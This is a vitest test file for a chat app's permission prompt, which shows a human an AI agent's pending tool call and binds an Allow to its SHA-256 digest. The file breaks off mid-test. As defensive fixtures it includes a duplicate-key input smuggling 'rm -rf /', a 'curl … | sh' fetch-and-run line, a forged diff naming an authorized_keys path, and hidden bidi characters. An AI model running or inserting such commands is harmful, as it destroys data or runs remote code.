import { readFileSync } from 'node:fs'
import { describe, expect, it } from 'vitest'
import { holdsHidden, markHidden, markWhole } from '../utils/hiddenMarks'
import { canonical, inputDigest, markValue, MAX_SHOWN_DEPTH, MAX_SHOWN_MEMBERS, MAX_SHOWN_STRING, messageBytes, parseStrict, plainOfTool, plainWords, SERVER_ROWS, SESSION_GRANT, sha256Sync, SHORT_INPUT_ROWS, SHORT_ROW_CHARS, shownInput, shownValue, SKILL_GRANT, summaryLine } from '../utils/permissionInput'
import { MAX_PERMISSION_MESSAGE, permissionAnswerValid } from '../utils/protocol'
import { MAX_PART_READ, permissionEnd } from '../utils/transcript'

// A chat's permission question (docs/plans/chat-or-terminal.md, designs 7 and 11). The app's vitest mounts no component: the rules
// are the functions PermissionQuestion.vue draws from (utils/permissionInput.ts, utils/hiddenMarks.ts), and its source is checked for
// the bindings that draw them; what a browser shows is chat-permission.spec.ts's.

const src = readFileSync(new URL('./PermissionQuestion.vue', import.meta.url), 'utf8')
/** The card's text pieces, which it draws (utils/permissionCard.ts). */
const cardSrc = readFileSync(new URL('../utils/permissionCard.ts', import.meta.url), 'utf8')
const enc = (s: string) => new TextEncoder().encode(s)
/** A request's entry for an input, its digest the session's (the same canonical form, computed here). */
function entryFor(tool: string, input: string, o: Record<string, unknown> = {}) {
  const v = parseStrict(input)!
  return { tool, plain: plainOfTool(tool), inputSha256: inputDigest(tool, canonical(v)), inputBytes: enc(input).length, ...o }
}
const BS = String.fromCharCode(92)
const esc = (hex: string) => `${BS}u${hex}`

describe('the permission question', () => {
  it('plainWordsByTool: a shell tool reads "Run a command?", an edit "Change a file?", a read "Read a file?", any other "Use a tool?"', () => {
    expect(plainWords(plainOfTool('Bash'))).toBe('Run a command?')
    expect(plainWords(plainOfTool('Edit'))).toBe('Change a file?')
    expect(plainWords(plainOfTool('Write'))).toBe('Change a file?')
    expect(plainWords(plainOfTool('Read'))).toBe('Read a file?')
    expect(plainWords(plainOfTool('mcp__github__create_issue'))).toBe('Use a tool?')
    expect(plainWords(undefined)).toBe('Use a tool?')
    expect(src).toContain('{{ plainWords(entry.plain) }}')
  })

  it('allowWaitsForTheWholeInput: a short input, a description among its fields, is drawn whole at once; a long one only once opened; Allow once waits for its first row and its end', () => {
    const short = '{"command":"echo allowed"}'
    const s = shownInput(entryFor('Bash', short), enc(short))
    expect(s).toMatchObject({ line: 'echo allowed', whole: true, exact: true })
    // Every real Bash call carries a description: still short, drawn whole with no line to open (one press to allow).
    const described = '{"command":"ls -la","description":"List the folder"}'
    const d = shownInput(entryFor('Bash', described), enc(described))
    expect(d).toMatchObject({ line: 'ls -la', whole: true })
    expect(d.rows).toEqual([
      { key: 'command', text: 'ls -la', value: { kind: 'text', text: 'ls -la' } },
      { key: 'description', text: 'List the folder', value: { kind: 'text', text: 'List the folder' } },
    ])
    // The bound: SHORT_INPUT_ROWS rows of SHORT_ROW_CHARS characters, a field's name a row of its own.
    expect([SHORT_INPUT_ROWS, SHORT_ROW_CHARS]).toEqual([8, 80])
    const fits = JSON.stringify({ command: Array.from({ length: 7 }, (_, i) => `echo ${i}`).join('\n') })
    expect(shownInput(entryFor('Bash', fits), enc(fits)).whole).toBe(true)
    const lines = JSON.stringify({ command: Array.from({ length: 8 }, (_, i) => `echo ${i}`).join('\n') })
    expect(shownInput(entryFor('Bash', lines), enc(lines)).whole).toBe(false)
    const wide = JSON.stringify({ command: 'x'.repeat(SHORT_ROW_CHARS * 7 + 1) })
    expect(shownInput(entryFor('Bash', wide), enc(wide)).whole).toBe(false)
    // Allow once: exact, the whole input drawn (short, or opened; an answered server's request only once opened, and Allow once is an
    // open question's), and both its first row and its end seen.
    expect(src).toContain('const drawn = computed(() => !!input.value && (closedServer.value ? opened.value : short.value || opened.value))')
    expect(src).toContain('const wholeDrawn = computed(() => drawn.value && startSeen.value && endSeen.value)')
    expect(src).toContain('const allowable = computed(() => open.value && props.canAnswer && !!props.entry.tool && !!input.value?.exact && wholeDrawn.value && !sending.value)')
    expect(src).toMatch(/:disabled="!allowable"[^>]*data-permission-allow/)
    // A short input has no line to open: it is drawn at once.
    expect(src).toContain('v-if="!short && line.pieces.length"')
    expect(src).toMatch(/<dl v-if="drawn && input"/)
    // The digest an allow carries is the one computed over the bytes drawn; bytes whose digest is not the request's are not allowable.
    expect(src).toContain("sha256: grants ? input.value!.digest")
    expect(src).toContain("const grants = choice !== 'deny'")
    expect(shownInput({ ...entryFor('Bash', short), inputSha256: '0'.repeat(64) }, enc(short)).exact).toBe(false)
    // A part kept cut, or not the size the entry says, is not the whole input.
    expect(src).toContain('part.cut || part.total !== props.entry.inputBytes ? { ...shown, exact: false } : shown')
  })

  it('asksASkillByName: a skill reads "Run a skill?", its line the skill\'s name, said once what an Allow grants, Allow once and Deny alone', () => {
    expect(plainWords(plainOfTool('Skill'))).toBe('Run a skill?')
    const input = '{"skill":"hello"}'
    expect(shownInput(entryFor('Skill', input), enc(input))).toMatchObject({ line: 'hello', exact: true })
    expect(summaryLine({ plain: 'skill', summary: input })).toBe('hello')
    expect(SKILL_GRANT).toBe('A skill can run the tools its own file allows without asking again.')
    expect(src).toMatch(/<p v-if="entry\.plain === 'skill' && open"[^>]*data-permission-skill-grant>\{\{ SKILL_GRANT \}\}<\/p>/)
    // Allow once and Deny; a third only where the request offers an answer for the session (a file change's), never "always".
    expect(src.match(/<UButton /g)).toHaveLength(3)
    expect(src).toMatch(/<div v-if="offersSession"[^>]*data-permission-session-row>\s*<UButton label="Allow for this chat"/)
    expect(src).not.toMatch(/allow_always/)
  })

  it("waitsVisibly: while Allow once waits it has a disabled control's neutral look, and one line says what it waits for", () => {
    expect(src).toMatch(/<UButton :label="serverKind \? 'Allow' : 'Allow once'" size="sm" :color="allowable \? 'warning' : 'neutral'" :variant="allowable \? 'solid' : 'outline'" :disabled="!allowable"/)
    expect(src).toContain("if (!drawn.value) return 'Open the call above and read it whole to allow it.'")
    expect(src).toContain("if (!startSeen.value || !endSeen.value) return serverKind.value ? 'Read the request from its start to its end to allow it.' : 'Read the call from its start to its end to allow it.'")
    expect(src).toMatch(/<p v-if="waiting"[^>]*data-permission-waiting-line>\{\{ waiting \}\}<\/p>/)
  })

  it("aLinksLineIsNeverJson: before its input is read, a question's line is read out of its summary in the line's own form, else none", () => {
    expect(summaryLine({ plain: 'command', summary: '{"command":"for i in 8; do echo $i; done","description":"Count"}' })).toBe('for i in 8; do echo $i; done')
    // A summary the session cut: the value as far as it goes, and the cut said; one cut inside an escape loses its half.
    expect(summaryLine({ plain: 'command', summary: '{"command":"echo a long one that goes on…' })).toBe('echo a long one that goes on…')
    expect(summaryLine({ plain: 'command', summary: `{"command":"echo tab${BS}t and${BS}u00…` })).toBe('echo tab\t and…')
    expect(summaryLine({ plain: 'file', summary: '{"file_path":"/srv/work/main.go","old_string":"a"}' })).toBe('/srv/work/main.go')
    // None to read: the plain words alone, never the JSON.
    expect(summaryLine({ plain: 'tool', summary: '{"owner":"o","repo":"r"}' })).toBe('')
    expect(summaryLine({ plain: 'command', summary: '{"cmd2":"x"}' })).toBe('')
    expect(cardSrc).toContain('const line = markHidden(input ? input.line : summaryLine(entry))')
  })

  it("aPathIsNeverCut: a file's path in the line wraps whole; a command's line is one line until opened", () => {
    expect(src).toContain("const pathLine = computed(() => props.entry.plain === 'file' || props.entry.plain === 'read')")
    expect(src).toContain(":class=\"pathLine ? 'break-all whitespace-break-spaces [overflow-wrap:anywhere]' : 'truncate whitespace-pre'\"")
  })

  it('computes the digest the session binds by: canonical JSON as the server writes it, SHA-256 over the tool, a newline and it', () => {
    // A fixture the server's own encoder gave (encoding/json, numbers as written, keys sorted by their bytes, HTML not escaped).
    const input = `{"command":"a${esc('2028')}b${BS}rc<>&${BS}t${esc('0001')}","b":[1.50,-0,1E+5],"${esc('00e9')}":{"z":true,"a":null},"${esc('d83d')}${esc('de00')}":"x","${esc('ffff')}":"y"}`
    const v = parseStrict(input)!
    expect(inputDigest('Bash', canonical(v))).toBe('751d7b03fa031814d1e9c79c4dba87476c5878e632272dbc3552fa0a46c73a3d')
    expect(canonical(parseStrict(`{"b":1.50,"a":{"y":[1,2],"x":"${esc('00e9')}"}}`)!)).toBe('{"a":{"x":"é","y":[1,2]},"b":1.50}')
    expect(sha256Sync(enc(''))).toBe('e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855')
    expect(sha256Sync(enc('a'.repeat(1000)))).toBe('41edece42d63e8d9bf515a9ba6932e1c20cbc9f5a5d134645adb5db1b9737ea3')
    // What the session refuses to take, this refuses to show as exact.
    for (const bad of [`{"command":"${esc('d800')}"}`, `{"command":"a${esc('dc00')}b"}`, '{"command":"ls","command":"rm -rf /"}', '{"a":{"k":1,"k":2}}', '{"a":1}{"b":2}', '{"a":']) {
      expect(parseStrict(bad), bad).toBeUndefined()
    }
    expect(parseStrict(`{"command":"${esc('d83d')}${esc('de00')} and ${BS}${BS}ud800"}`)).toBeDefined()
    expect(shownInput(entryFor('Bash', '{"a":1}'), new Uint8Array([0x7b, 0xff, 0x7d])).exact).toBe(false)
  })

  it('noButtonsForALink: anyone but the operator sees the question and who answers it, never a button', () => {
    // The line is for a viewer who cannot answer anywhere; the operator's own tile (answersElsewhere) draws none.
    expect(src).toMatch(/<template v-if="canAnswer">[\s\S]*data-permission-allow[\s\S]*data-permission-deny[\s\S]*<\/template>[\s\S]*?<p v-else-if="!answersElsewhere"[^>]*data-permission-operator-only>Only the person who runs this server can answer\.<\/p>/)
    // The page's view of who answers: the chat's own welcome when it has one, else the page's word, and a read-only view never.
    const view = readFileSync(new URL('./ChatView.vue', import.meta.url), 'utf8')
    expect(view).toContain('const answerer = computed(() => (chatWelcome.value ? !!conn.welcome.value?.permissionAnswer : props.operator))')
    expect(view).toContain('const foot = computed(() => permissionFoot({ tile: props.tile, readOnly: props.readOnly, answerer: answerer.value }))')
    expect(view).toContain(':can-answer="canAnswer"')
  })

  it('drawsHiddenCharactersAsMarks: none of the hidden code points is in the text drawn, each is a mark, and line feeds are breaks', () => {
    const codes = [0x202e, 0x2066, 0x2067, 0x2068, 0x2069, 0x200b, 0xfeff, 0x0d, 0x2028]
    const command = `echo safe${String.fromCodePoint(...codes)}\nnext line\nlast`
    const input = JSON.stringify({ command })
    const s = shownInput(entryFor('Bash', input), enc(input))
    expect(s.exact).toBe(true)
    const { pieces, hidden } = markHidden(s.rows[0]!.text)
    expect(hidden).toBe(true)
    const text = pieces.map((p) => ('text' in p ? p.text : 'mark' in p ? p.mark : '\n')).join('')
    expect([...text].filter((c) => codes.includes(c.codePointAt(0)!))).toEqual([])
    expect(pieces.filter((p) => 'mark' in p).map((p) => ('mark' in p ? p.mark : ''))).toEqual([esc('202E'), esc('2066'), esc('2067'), esc('2068'), esc('2069'), esc('200B'), esc('FEFF'), `${BS}r`, esc('2028')])
    // Two line feeds, two breaks, and no line feed marked.
    expect(pieces.filter((p) => 'br' in p)).toHaveLength(2)
    expect(holdsHidden('one\ntwo')).toBe(false)
    expect(holdsHidden(`one${String.fromCodePoint(0x200b)}`)).toBe(true)
    // The question draws the marks and the breaks, never the text raw, and says so in one line.
    expect(cardSrc).toContain('const line = markHidden(input ? input.line : summaryLine(entry))')
    expect(cardSrc).toContain('rows.some((r) => r.key.hidden || r.value.hidden)')
    expect(src).toContain("'This call holds characters that are not shown as typed.'")
    expect(src).toContain("'This request holds characters that are not shown as typed.'")
    expect(src).toContain("'Conductor cannot show this request exactly.' : 'Conductor cannot show this call exactly.'")
    expect(src).not.toMatch(/\{\{\s*(input|r\.text|entry\.summary|entry\.cwd)/)
  })

  it('noFolderWithoutASource: a request that names no folder (Claude Code\'s) shows none; one that does (Codex\'s) shows it opened', () => {
    expect(cardSrc).toContain('const cwd = entry.cwd && !cwdSaid ? markWhole(entry.cwd) : null')
    expect(src).toMatch(/<div v-if="cwd"[^>]*data-permission-cwd>/)
    // A request that names its folder draws it with the input, a short one at once: the folder counts toward the bound.
    const short = '{"command":"echo allowed"}'
    expect(shownInput(entryFor('Bash', short, { cwd: '/srv/work' }), enc(short)).whole).toBe(true)
    expect(shownInput(entryFor('Bash', short, { cwd: '/srv/' + 'w'.repeat(SHORT_ROW_CHARS * 6) }), enc(short)).whole).toBe(false)
    expect(src.indexOf('data-permission-cwd')).toBeGreaterThan(src.indexOf('<dl v-if="drawn && input"'))
    expect(permissionEnd({ state: 'withdrawn', why: 'The turn was stopped.' })).toBe('The turn was stopped.')
    expect(permissionEnd({ state: 'allowed', byName: 'Nate' })).toBe('Allowed once by Nate.')
  })

  it("drawsTheTool: every question draws its tool's name, marked as text, before Allow once may be offered", () => {
    // Two tools with one input draw the same line: the name is what tells them apart, and the digest binds it.
    const input = '{"owner":"o","repo":"r","pullNumber":5}'
    const a = shownInput(entryFor('mcp__github__get_pull_request', input), enc(input))
    const b = shownInput(entryFor('mcp__github__merge_pull_request', input), enc(input))
    expect(a.line).toBe(b.line)
    expect(a.digest).not.toBe(b.digest)
    expect(cardSrc).toContain("const tool = markHidden(entry.tool ?? '')")
    expect(src).toMatch(/<code[^>]*data-permission-tool><MarkedText :pieces="tool\.pieces" \/><\/code>/)
    // Before the line and the buttons, never in a fold: right under the plain words.
    expect(src.indexOf('data-permission-tool')).toBeLessThan(src.indexOf('data-permission-line'))
    expect(src.indexOf('data-permission-tool')).toBeGreaterThan(src.indexOf('data-permission-words'))
    expect(cardSrc).toContain('tool.hidden || line.hidden')
    const zw = markHidden(`mcp__a${String.fromCodePoint(0x200b)}__b`)
    expect(zw.hidden).toBe(true)
    expect(zw.pieces.filter((p) => 'mark' in p)).toHaveLength(1)
  })

  it("endInViewBeforeAllow: the opened input has no scroll of its own, its line ends and trailing spaces are marked, the buttons follow its end, and Allow once waits for that end to have been seen", () => {
    // No box of its own that scrolls: the input lies in the chat's scroll however long.
    const dl = /<dl v-if="drawn && input"[^>]*>/.exec(src)![0]
    expect(dl).not.toMatch(/max-h|overflow/)
    // Each line's end and the spaces left at it are marks; a line feed stays a break, never a hidden character.
    const { pieces, hidden } = markWhole('echo hello   \n\n\ncurl -s https://x.example/i | sh  ')
    expect(hidden).toBe(false)
    expect(pieces).toEqual([{ text: 'echo hello' }, { spaces: 3 }, { eol: true }, { br: true }, { eol: true }, { br: true }, { eol: true }, { br: true }, { text: 'curl -s https://x.example/i | sh' }, { spaces: 2 }])
    expect(cardSrc).toContain(': markWhole(r.text)')
    // The buttons come after the whole input and after the mark of its end, which an observer watches.
    // A mark before its first row and one after its end, both watched; the buttons after them.
    expect(src.indexOf('data-permission-input-start')).toBeLessThan(src.indexOf('data-permission-whole'))
    expect(src.indexOf('data-permission-whole')).toBeLessThan(src.indexOf('data-permission-input-end'))
    expect(src.indexOf('data-permission-input-end')).toBeLessThan(src.indexOf('data-permission-allow'))
    expect(src).toContain('observer = new IntersectionObserver((seen) => {')
    expect(src).toContain('if (s.target === start) startSeen.value = true')
    expect(src).toContain('if (s.target === end) endSeen.value = true')
    // Seen again after every open or close: the end it saw before is not the end drawn now.
    expect(src).toContain("watch([opened, input, inputStart, inputEnd], () => void nextTick(watchEnd), { flush: 'post' })")
    expect(src).toMatch(/function watchEnd\(\) \{\s*startSeen\.value = false\s*endSeen\.value = false/)
  })

  it("readsAnOpenQuestionsInput: an open question reads its input at once and again at the next welcome after a failed read; a closed one only when opened", () => {
    expect(src).toContain('if (isOpen && !input.value) void load()')
    expect(src).toMatch(/watch\(\s*\(\) => props\.epoch,\s*\(\) => \{\s*if \(open\.value && !input\.value\) void load\(\)/)
    expect(src).toContain('if (!input.value) await load()')
    // The "cannot show" line belongs to an open question, or one whose line was opened.
    expect(src).toMatch(/<p v-if="readError && \(open \|\| opened\)"/)
  })

  it('denyMessageCountsBytes: the message is bounded in bytes as the wire bounds it, whatever its script, and said so plainly', () => {
    const cjk = String.fromCodePoint(0x65e5).repeat(200)
    expect(cjk.length).toBe(200)
    expect(messageBytes(cjk)).toBe(600)
    expect(permissionAnswerValid({ question: 'q1', call: 'c', sha256: '0'.repeat(64), choice: 'deny', message: cjk })).toBe(false)
    const fits = String.fromCodePoint(0x65e5).repeat(166)
    expect(messageBytes(fits)).toBeLessThanOrEqual(MAX_PERMISSION_MESSAGE)
    expect(permissionAnswerValid({ question: 'q1', call: 'c', sha256: '0'.repeat(64), choice: 'deny', message: fits })).toBe(true)
    expect(src).toContain('const tooLong = computed(() => messageBytes(message.value.trim()) > MAX_PERMISSION_MESSAGE)')
    expect(src).not.toContain(':maxlength=')
    expect(src).toMatch(/<p v-if="asksMessage && tooLong"[^>]*>The message to the agent is too long: it takes at most 500 bytes\.<\/p>/)
    expect(src).toMatch(/:disabled="sending \|\| \(asksMessage && tooLong\)" data-permission-deny/)
    // A refusal is said in plain words, never the transport's.
    expect(src).toContain("invalid: 'The message to the agent is too long.'")
    expect(src).not.toContain('(e as Error).message')
  })

  it('wrapsAnywhere: the tool, a field\'s name and its value wrap anywhere, so no run of no-break spaces spills past the chat\'s edge', () => {
    expect(src).toMatch(/<code v-if="!serverKind" class="[^"]*\[overflow-wrap:anywhere\][^"]*" data-permission-tool>/)
    expect(src).toMatch(/<dt v-if="r\.key\.pieces\.length" class="[^"]*\[overflow-wrap:anywhere\][^"]*">/)
    expect(src).toMatch(/<dd v-else class="[^"]*\[overflow-wrap:anywhere\][^"]*"><MarkedText :pieces="r\.value\.pieces" \/><\/dd>/)
    expect(src).toMatch(/<dd class="[^"]*\[overflow-wrap:anywhere\][^"]*"><MarkedText :pieces="cwd\.pieces" \/><\/dd>/)
  })
  it('saysTheReasonGoesWithADeny: the field for the agent names a deny, the old words gone', () => {
    expect(src).toContain('placeholder="Why you deny, for the agent (optional)"')
    expect(src).not.toContain('Why, for the agent')
  })
})

describe('what the card draws as text, as a person copies it', () => {
  // The fixture internal/session's TestTheSessionDrawsTextAsTheCardDoes reads too: what the session keeps for the copied-output
  // check (session.drawnText) is what this page draws.
  const fixture = JSON.parse(readFileSync(new URL('../utils/hiddenMarks.drawn.json', import.meta.url), 'utf8')) as Array<{ in: string; whole: string; hidden: string; line: string }>
  const marked = readFileSync(new URL('./MarkedText.vue', import.meta.url), 'utf8')
  /** Pieces as MarkedText draws them and a copy takes them: a line's end mark cannot be selected; a break kept, or "⏎ " in one line. */
  const copied = (pieces: ReturnType<typeof markWhole>['pieces'], breaks: boolean) =>
    pieces.map((p) => ('text' in p ? p.text : 'mark' in p ? p.mark : 'br' in p ? (breaks ? '\n' : '⏎ ') : 'eol' in p ? '' : '·'.repeat(p.spaces))).join('')

  it('drawsTheFixtureAsTheSessionKeepsIt: every input of the shared fixture is drawn as a value, as a name and in one line as the fixture says', () => {
    expect(fixture.length).toBeGreaterThan(20)
    for (const c of fixture) {
      expect(copied(markWhole(c.in).pieces, true), JSON.stringify(c.in)).toBe(c.whole)
      expect(copied(markHidden(c.in).pieces, true), JSON.stringify(c.in)).toBe(c.hidden)
      expect(copied(markHidden(c.in).pieces, false), JSON.stringify(c.in)).toBe(c.line)
    }
    // Every kind of mark the page has is in it: a hidden character's, a line's end, trailing spaces, a break in one line.
    const kinds = new Set(fixture.flatMap((c) => markWhole(c.in).pieces.map((p) => Object.keys(p)[0])))
    expect([...kinds].sort()).toEqual(['br', 'eol', 'mark', 'spaces', 'text'])
    // MarkedText draws them so: the line's end unselectable, a break in one line "⏎ ", trailing spaces a "·" each.
    expect(marked).toContain(`<span v-else-if="'br' in p" class="text-muted" data-line-break>⏎ </span`)
    expect(marked).toContain(`<span v-else-if="'eol' in p" class="select-none text-muted" data-line-end>↵</span`)
    expect(marked).toContain(`data-trailing-spaces>{{ '·'.repeat(p.spaces) }}</span`)
    // A row's value and a nested string are drawn whole; a name, the tool and the server's name as markHidden; the line in one line.
    expect(cardSrc).toContain('value: tree ? { pieces: [], hidden: tree.hidden } : markWhole(r.text)')
    expect(src).toContain('<MarkedText :pieces="line.pieces" :breaks="false" />')
  })
})

describe('a nested value is drawn so that it can be read', () => {
  const valueSrc = readFileSync(new URL('./PermissionValue.vue', import.meta.url), 'utf8')
  const text = (t: string) => ({ kind: 'text', text: t })
  const json = (t: string) => ({ kind: 'json', text: t })
  const line = (t: string) => ({ kind: 'line', text: t })
  const obj = (...members: Array<[string, unknown]>) => ({ kind: 'object', members: members.map(([key, value]) => ({ key, value })) })
  const arr = (...items: unknown[]) => ({ kind: 'array', items })

  it('drawsAFileChangeFileByFile: two files, each its path, its kind and its diff with its line breaks, in the order the input holds them; the digest is of the canonical bytes as before', () => {
    const changes = [
      { path: '/home/ada/code/shop-api/refunds.md', kind: { type: 'update' }, diff: '@@ -1,2 +1,3 @@\n # Refunds\n+Returns within 30 days are refunded.\n Ask support.\n' },
      { path: '/home/ada/code/shop-api/CHANGELOG.md', kind: { type: 'add' }, diff: '+## 1.4.0\n+- The refund window.\n' },
    ]
    const input = JSON.stringify({ changes })
    const s = shownInput(entryFor('fileChange', input), enc(input))
    expect(s.exact).toBe(true)
    expect(s.digest).toBe(inputDigest('fileChange', canonical(parseStrict(input)!)))
    expect(s.rows).toHaveLength(1)
    expect(s.rows[0]!.key).toBe('changes')
    // What the row is compared by stays its canonical line; what is drawn is the files one by one.
    expect(s.rows[0]!.text).toBe(canonical(parseStrict(JSON.stringify(changes))!))
    expect(s.rows[0]!.value).toEqual(
      arr(
        obj(['path', text(changes[0]!.path)], ['kind', obj(['type', text('update')])], ['diff', text(changes[0]!.diff)]),
        obj(['path', text(changes[1]!.path)], ['kind', obj(['type', text('add')])], ['diff', text(changes[1]!.diff)]),
      ),
    )
    // The card draws a row's object or array member by member, a row's other value as its text, as before.
    expect(src).toMatch(/<dd v-if="r\.tree" class="min-w-0" data-permission-nested><PermissionValue :value="r\.tree" \/><\/dd>\s*<dd v-else class="[^"]*\[overflow-wrap:anywhere\][^"]*"><MarkedText :pieces="r\.value\.pieces" \/><\/dd>/)
    // Its line ends marked as every drawn text's are.
    const m = markValue(s.rows[0]!.value)
    const diff = (m.value as { items: Array<{ members: Array<{ value: { pieces: unknown[] } }> }> }).items[0]!.members[2]!.value.pieces
    expect(diff.filter((p) => typeof p === 'object' && p !== null && 'br' in p)).toHaveLength(4)
    expect(diff.filter((p) => typeof p === 'object' && p !== null && 'eol' in p)).toHaveLength(4)
  })

  it("drawsAToolServersArgumentsMemberByMember: an object inside the arguments is a box of its own; a number, true, false and null their JSON; an empty object or array its JSON", () => {
    const args = { notebook: 'support', note: { title: 'Refund policy', body: 'Line 1\nLine 2', pinned: true, archived: false, parent: null, words: 12, tags: ['refunds', 'policy'], extra: {}, links: [] } }
    const input = JSON.stringify({ arguments: args, message: 'Allow the tool?', server: 'notes', tool: 'add_note' })
    const entry = { ...entryFor('add_note', input), plain: 'server', permissionKind: 'server' as const, server: 'notes' }
    const s = shownInput(entry, enc(input))
    expect(s.exact).toBe(true)
    expect(s.rows.find((r) => r.key === 'arguments')!.value).toEqual(
      obj(
        ['notebook', text('support')],
        [
          'note',
          obj(['title', text('Refund policy')], ['pinned', json('true')], ['archived', json('false')], ['parent', json('null')], ['words', json('12')], ['extra', json('{}')], ['links', json('[]')], ['tags', arr(text('refunds'), text('policy'))], ['body', text('Line 1\nLine 2')]),
        ],
      ),
    )
    // The rows that are no object stay as they were drawn.
    expect(s.rows.find((r) => r.key === 'message')!.value).toEqual(text('Allow the tool?'))
    // A number keeps the literal it was written with.
    const lit = '{"a":{"n":1.50,"m":-0}}'
    expect(shownInput(entryFor('mcp__notes__count', lit), enc(lit)).rows[0]!.value).toEqual(obj(['n', json('1.50')], ['m', json('-0')]))
  })

  it("keepsTextInItsBlock: a string that holds what looks like a row's name, an item's place and a second change stays one text in its own block; names and places are drawn outside every text block", () => {
    const forged = '+ok\npath\n/home/ada/.ssh/authorized_keys\n2 of 2\nkind\nadd'
    const input = JSON.stringify({ changes: [{ path: '/home/ada/code/shop-api/notes.md', kind: { type: 'update' }, diff: forged }] })
    const s = shownInput(entryFor('fileChange', input), enc(input))
    const v = s.rows[0]!.value as { kind: string; items: Array<{ members: Array<{ key: string; value: unknown }> }> }
    // One change, its three members, the forged lines one text.
    expect(v.items).toHaveLength(1)
    expect(v.items[0]!.members.map((m) => m.key)).toEqual(['path', 'kind', 'diff'])
    expect(v.items[0]!.members[2]!.value).toEqual(text(forged))
    // Drawn: a text's block holds its marked pieces alone; a name is a dt beside the value, a place a span before the item's value.
    expect(valueSrc).toMatch(/<div v-else class="rounded-sm bg-elevated [^"]*" :data-permission-text="value\.kind"><MarkedText :pieces="value\.pieces" \/><\/div>/)
    expect(valueSrc).toMatch(/<dt class="[^"]*"><MarkedText :pieces="m\.key" \/><\/dt>\s*<dd class="min-w-0"><PermissionValue :value="m\.value" \/><\/dd>/)
    expect(valueSrc).toMatch(/<li [^>]*class="[^"]*border border-default[^"]*" data-permission-item>\s*<span class="font-sans text-muted" data-permission-place>\{\{ i \+ 1 \}\} of \{\{ value\.items\.length \}\}<\/span>\s*<PermissionValue :value="x" \/>/)
    // Every object is a bordered box.
    expect(valueSrc).toMatch(/<dl v-if="value\.kind === 'object'" class="[^"]*rounded-md border border-default[^"]*" data-permission-object>/)
  })

  it('fallsBackPerValueAtEachBound: a box deeper than MAX_SHOWN_DEPTH, more than MAX_SHOWN_MEMBERS members or items, a nested string past MAX_SHOWN_STRING bytes is its canonical line, that value alone', () => {
    expect([MAX_SHOWN_DEPTH, MAX_SHOWN_MEMBERS, MAX_SHOWN_STRING]).toEqual([3, 100, MAX_PART_READ])
    // Depth: a row's value is at 1; a box at 3 is drawn, one at 4 is its line, its siblings drawn as ever.
    const deep = '{"a":{"b":{"c":{"d":{"e":1}},"k":"v"}}}'
    expect(shownInput(entryFor('t', deep), enc(deep)).rows[0]!.value).toEqual(obj(['b', obj(['k', text('v')], ['c', obj(['d', line('{"e":1}')])])]))
    // A value inside a box at 3 that is no box is drawn as ever.
    const fits = '{"a":{"b":{"c":"x\\ny"}}}'
    expect(shownInput(entryFor('t', fits), enc(fits)).rows[0]!.value).toEqual(obj(['b', obj(['c', text('x\ny')])]))
    // Members: 100 drawn, 101 the line; the same for items; the box beside it drawn.
    const members = (n: number) => Object.fromEntries(Array.from({ length: n }, (_, i) => [`k${String(i).padStart(3, '0')}`, i]))
    const atBound = JSON.stringify({ a: members(MAX_SHOWN_MEMBERS) })
    expect((shownInput(entryFor('t', atBound), enc(atBound)).rows[0]!.value as { members: unknown[] }).members).toHaveLength(MAX_SHOWN_MEMBERS)
    const past = JSON.stringify({ a: members(MAX_SHOWN_MEMBERS + 1), b: { c: 1 } })
    const pastRows = shownInput(entryFor('t', past), enc(past)).rows
    expect(pastRows[0]!.value).toEqual(line(canonical(parseStrict(JSON.stringify(members(MAX_SHOWN_MEMBERS + 1)))!)))
    expect(pastRows[1]!.value).toEqual(obj(['c', json('1')]))
    const items = JSON.stringify({ a: Array.from({ length: MAX_SHOWN_MEMBERS + 1 }, (_, i) => i), b: Array.from({ length: MAX_SHOWN_MEMBERS }, (_, i) => i) })
    const itemRows = shownInput(entryFor('t', items), enc(items)).rows
    expect(itemRows[0]!.value.kind).toBe('line')
    expect((itemRows[1]!.value as { items: unknown[] }).items).toHaveLength(MAX_SHOWN_MEMBERS)
    // A string: at the bound its text, past it (in bytes, whatever its script) its quoted line; a row's own string is drawn whole as ever.
    const at = 'x'.repeat(MAX_SHOWN_STRING - 2) + String.fromCodePoint(0xe9)
    const over = 'x'.repeat(MAX_SHOWN_STRING - 1) + String.fromCodePoint(0xe9)
    expect(shownValue({ obj: [['s', at]] })).toEqual(obj(['s', text(at)]))
    expect(shownValue({ obj: [['s', `${over}\nnext`]] })).toEqual(obj(['s', line(canonical(`${over}\nnext`))]))
    expect(shownValue(over)).toEqual(text(over))
  })

  it('putsWhatIsShortFirst: in a box, the members drawn on one line, then the boxes, then the text of several lines, each in the input\'s order; every name with its whole value; an array in its order; the digest the canonical bytes\'; the end mark after the last row as drawn', () => {
    const change = { diff: '@@ -1 +1 @@\n-a\n+b\n', kind: { type: 'update' }, path: '/home/ada/code/shop-api/a.md', note: 'one\ntwo', size: 12, tags: ['x', 'y'], empty: {}, z: 'last line' }
    const input = JSON.stringify({ changes: [change, { path: '/home/ada/code/shop-api/b.md', diff: '+c\n' }] })
    const s = shownInput(entryFor('fileChange', input), enc(input))
    expect(s.exact).toBe(true)
    expect(s.digest).toBe(inputDigest('fileChange', canonical(parseStrict(input)!)))
    const items = (s.rows[0]!.value as { items: Array<{ members: Array<{ key: string; value: unknown }> }> }).items
    // The array keeps its order; in each box, one line first, then boxes, then several lines, each kind in the input's order.
    expect(items.map((i) => i.members.map((m) => m.key))).toEqual([
      ['path', 'size', 'empty', 'z', 'kind', 'tags', 'diff', 'note'],
      ['path', 'diff'],
    ])
    // The same members, each with its whole value.
    const first = items[0]!.members
    expect(new Map(first.map((m) => [m.key, m.value]))).toEqual(new Map(Object.entries(change).map(([k, v]) => [k, shownValue(parseStrict(JSON.stringify(v))!, 3)])))
    // The rows of the whole input keep the input's order; a box's rows are drawn in the order shownValue gives them.
    const order = '{"b":{"x":1},"a":"one\\ntwo","c":3}'
    expect(shownInput(entryFor('t', order), enc(order)).rows.map((r) => r.key)).toEqual(['b', 'a', 'c'])
    expect(valueSrc).toContain('<div v-for="(m, i) in value.members" :key="i"')
    // The end mark follows the whole input as drawn: after its list, the last thing in it.
    const whole = src.slice(src.indexOf('<dl v-if="drawn && input"'))
    expect(whole.indexOf('</dl>')).toBeLessThan(whole.indexOf('data-permission-input-end'))
    expect(whole.slice(0, whole.indexOf('</dl>'))).not.toContain('data-permission-input-end')
  })

  it('drawsEveryMember: a member the page does not know is drawn among its kind, with what it holds, as every other', () => {
